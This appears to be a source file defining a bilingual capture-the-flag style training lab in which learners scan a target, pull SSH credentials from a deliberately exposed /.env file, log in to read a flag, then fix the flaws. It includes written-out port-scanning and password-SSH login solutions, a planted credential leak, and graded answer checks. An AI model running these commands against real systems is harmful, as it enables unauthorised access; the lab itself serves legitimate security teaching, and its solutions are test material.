import { localized as t } from '../../i18n/locale';
import type { LabDefinition } from '../types';
import type { Random } from '../variation';
import { flag } from './helpers';

interface Values { ip: string; port: number; user: string; password: string; flag: string }

const defaults: Values = { ip: '10.0.20.10', port: 8080, user: 'deploy', password: 'summer2024', flag: 'FLAG{least-privilege-matters}' };
const randomValues = (random: Random): Values => ({
  ip: `10.0.20.${random.int(10, 99)}`,
  port: random.pick([8000, 8008, 8080, 8088, 8888]),
  user: random.pick(['deploy', 'ci', 'backup', 'staging']),
  password: `${random.pick(['summer', 'winter', 'spring', 'welcome'])}${random.int(2020, 2026)}`,
  flag: flag(random),
});


const SSH = 'ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10';

function build(v: Values): Pick<LabDefinition, 'nodes' | 'missions'> {
  return {
    nodes: [
      { name: 'attacker', role: t('Sua estação de teste', 'Your testing station'), ramMb: 128, interfaces: [{ network: 'range', address: '10.0.20.5/24' }], setup: [] },
      {
        name: 'target',
        role: t('Alvo vulnerável', 'Vulnerable target'),
        ramMb: 128,
        interfaces: [{ network: 'range', address: `${v.ip}/24` }],
        setup: [
          'mkdir -p /run/nginx /srv/www',
          "echo '<h1>Staging</h1><!-- TODO: remove /.env before release -->' > /srv/www/index.html",
          `printf 'APP_ENV=staging\\nSSH_USER=${v.user}\\nSSH_PASSWORD=${v.password}\\n' > /srv/www/.env`,
          `printf 'server {\\n  listen ${v.port};\\n  root /srv/www;\\n}\\n' > /etc/nginx/http.d/default.conf && nginx`,
          `adduser -D ${v.user} && echo '${v.user}:${v.password}' | chpasswd`,
          `echo '${v.flag}' > /home/${v.user}/flag.txt && chown ${v.user} /home/${v.user}/flag.txt && chmod 400 /home/${v.user}/flag.txt`,
          'ssh-keygen -q -t ed25519 -N "" -f /etc/ssh/ssh_host_ed25519_key && /usr/sbin/sshd',
        ],
      },
    ],
    missions: [
      {
        id: 'recon',
        title: t('Enumere o alvo', 'Enumerate the target'),
        instructions: t(`Descubra quais portas TCP de **${v.ip}** estão abertas entre 1 e 9000 e grave os números em \`/root/ports.txt\`, um por linha.`, `Find which TCP ports of **${v.ip}** are open between 1 and 9000 and write the numbers to \`/root/ports.txt\`, one per line.`),
        hints: [
          t('`nc -z -w 1 host porta` testa uma porta; um laço testa várias.', '`nc -z -w 1 host port` tests one port; a loop tests many.'),
          t('Comece pelas portas comuns: 21, 22, 80, 443, 3306, 5432 e as da família 8000/8080/8888.', 'Start with the common ones: 21, 22, 80, 443, 3306, 5432 and the 8000/8080/8888 family.'),
        ],
        checks: [
          { kind: 'exec', id: 'ports', title: t('Portas abertas registradas', 'Open ports recorded'), failure: t('A lista de portas está incompleta.', 'The port list is incomplete.'), weight: 20, node: 'attacker', run: `grep -qx 22 /root/ports.txt && grep -qx ${v.port} /root/ports.txt` },
        ],
        solution: [{ node: 'attacker', run: `for p in 21 22 80 443 3306 5432 8000 8008 8080 8088 8888; do nc -z -w 1 ${v.ip} $p </dev/null && echo $p; done > /root/ports.txt; true` }],
      },
      {
        id: 'exploit',
        title: t('Explore o que está exposto', 'Exploit what is exposed'),
        instructions: t('O servidor web publica um arquivo que não deveria. Use o que encontrar para ler a flag do usuário remoto e grave-a em `/root/flag.txt` na sua estação.', "The web server publishes a file it should not. Use what you find to read the remote user's flag and write it to `/root/flag.txt` on your station."),
        hints: [
          t('Leia o código-fonte da página inicial com `wget -qO-`.', 'Read the source of the home page with `wget -qO-`.'),
          t('O SSH aceita senha.', 'SSH accepts a password.'),
        ],
        checks: [
          { kind: 'file', id: 'flag', title: t('Flag capturada', 'Flag captured'), failure: t('/root/flag.txt não contém a flag.', '/root/flag.txt does not hold the flag.'), weight: 30, node: 'attacker', path: '/root/flag.txt', contains: v.flag },
        ],
        solution: [{ node: 'attacker', run: `printf '#!/bin/sh\\necho ${v.password}\\n' > /root/askpass && chmod 700 /root/askpass && SSH_ASKPASS=/root/askpass SSH_ASKPASS_REQUIRE=force ${SSH} -o LogLevel=ERROR ${v.user}@${v.ip} cat flag.txt > /root/flag.txt` }],
      },
      {
        id: 'remediate',
        title: t('Feche o caminho', 'Close the path'),
        instructions: t('No **target**: o site continua no ar, mas `/.env` não pode mais ser baixado, e o SSH não pode aceitar senha.', 'On the **target**: the site stays up, but `/.env` can no longer be downloaded and SSH must not accept passwords.'),
        hints: [
          t('Mova o arquivo para fora da raiz do site.', 'Move the file out of the web root.'),
          t('Desligue `PasswordAuthentication` e `KbdInteractiveAuthentication` e reinicie o sshd.', 'Turn off `PasswordAuthentication` and `KbdInteractiveAuthentication`, then restart sshd.'),
        ],
        checks: [
          { kind: 'exec', id: 'env-hidden', title: t('.env fora do alcance, site no ar', '.env unreachable, site up'), failure: t('A página deve continuar respondendo e /.env deve falhar.', 'The page must keep answering and /.env must fail.'), weight: 25, node: 'attacker', run: `wget -qO- -T 5 http://${v.ip}:${v.port}/ >/dev/null && ! wget -qO- -T 5 http://${v.ip}:${v.port}/.env` },
          // With no credential offered, the server's refusal lists the methods it still accepts.
          { kind: 'exec', id: 'password-off', title: t('SSH recusa senha', 'SSH refuses passwords'), failure: t('O servidor SSH ainda oferece autenticação por senha, ou não está no ar.', 'The SSH server still offers password authentication, or is down.'), weight: 25, node: 'attacker', run: `${SSH} -o BatchMode=yes -o PreferredAuthentications=none ${v.user}@${v.ip} true`, outputMatches: 'Permission denied \\(publickey\\)' },
        ],
        solution: [{ node: 'target', run: "mv /srv/www/.env /root/app.env && sed -i '1i PasswordAuthentication no\\nKbdInteractiveAuthentication no' /etc/ssh/sshd_config && kill $(cat /run/sshd.pid); sleep 1; /usr/sbin/sshd && sleep 1" }],
      },
    ],
  };
}

export const offensiveRecon: LabDefinition = {
  slug: 'offensive-recon',
  version: 1,
  category: 'offensive',
  difficulty: 'intermediate',
  minutes: 45,
  driver: 'wasm',
  title: t('Reconhecimento e acesso em um alvo autorizado', 'Recon and access on an authorised target'),
  summary: t(
    'Escopo autorizado: apenas a máquina alvo (target) deste laboratório, que não tem saída para nenhuma rede real. Enumere, explore e depois corrija. Testar sistemas sem autorização é crime.',
    'Authorised scope: only the target machine of this lab, which has no way out to any real network. Enumerate, exploit, then remediate. Testing systems without permission is a crime.',
  ),
  objectives: [
    t('Descobrir portas e serviços', 'Discover ports and services'),
    t('Achar arquivos expostos', 'Find exposed files'),
    t('Entender o risco de credenciais fracas e reutilizadas', 'Understand the risk of weak, reused credentials'),
    t('Remediar o que foi explorado', 'Remediate what was exploited'),
  ],
  prerequisites: [t('Redes, SSH e HTTP básicos', 'Basic networking, SSH and HTTP')],
  skills: ['offensive-security', 'pentest-methodology', 'web-app-security'],
  networks: [{ id: 'range', cidr: '10.0.20.0/24' }],
  ...build(defaults),
  vary: (random) => {
    const values = randomValues(random);
    return build(values);
  },
};
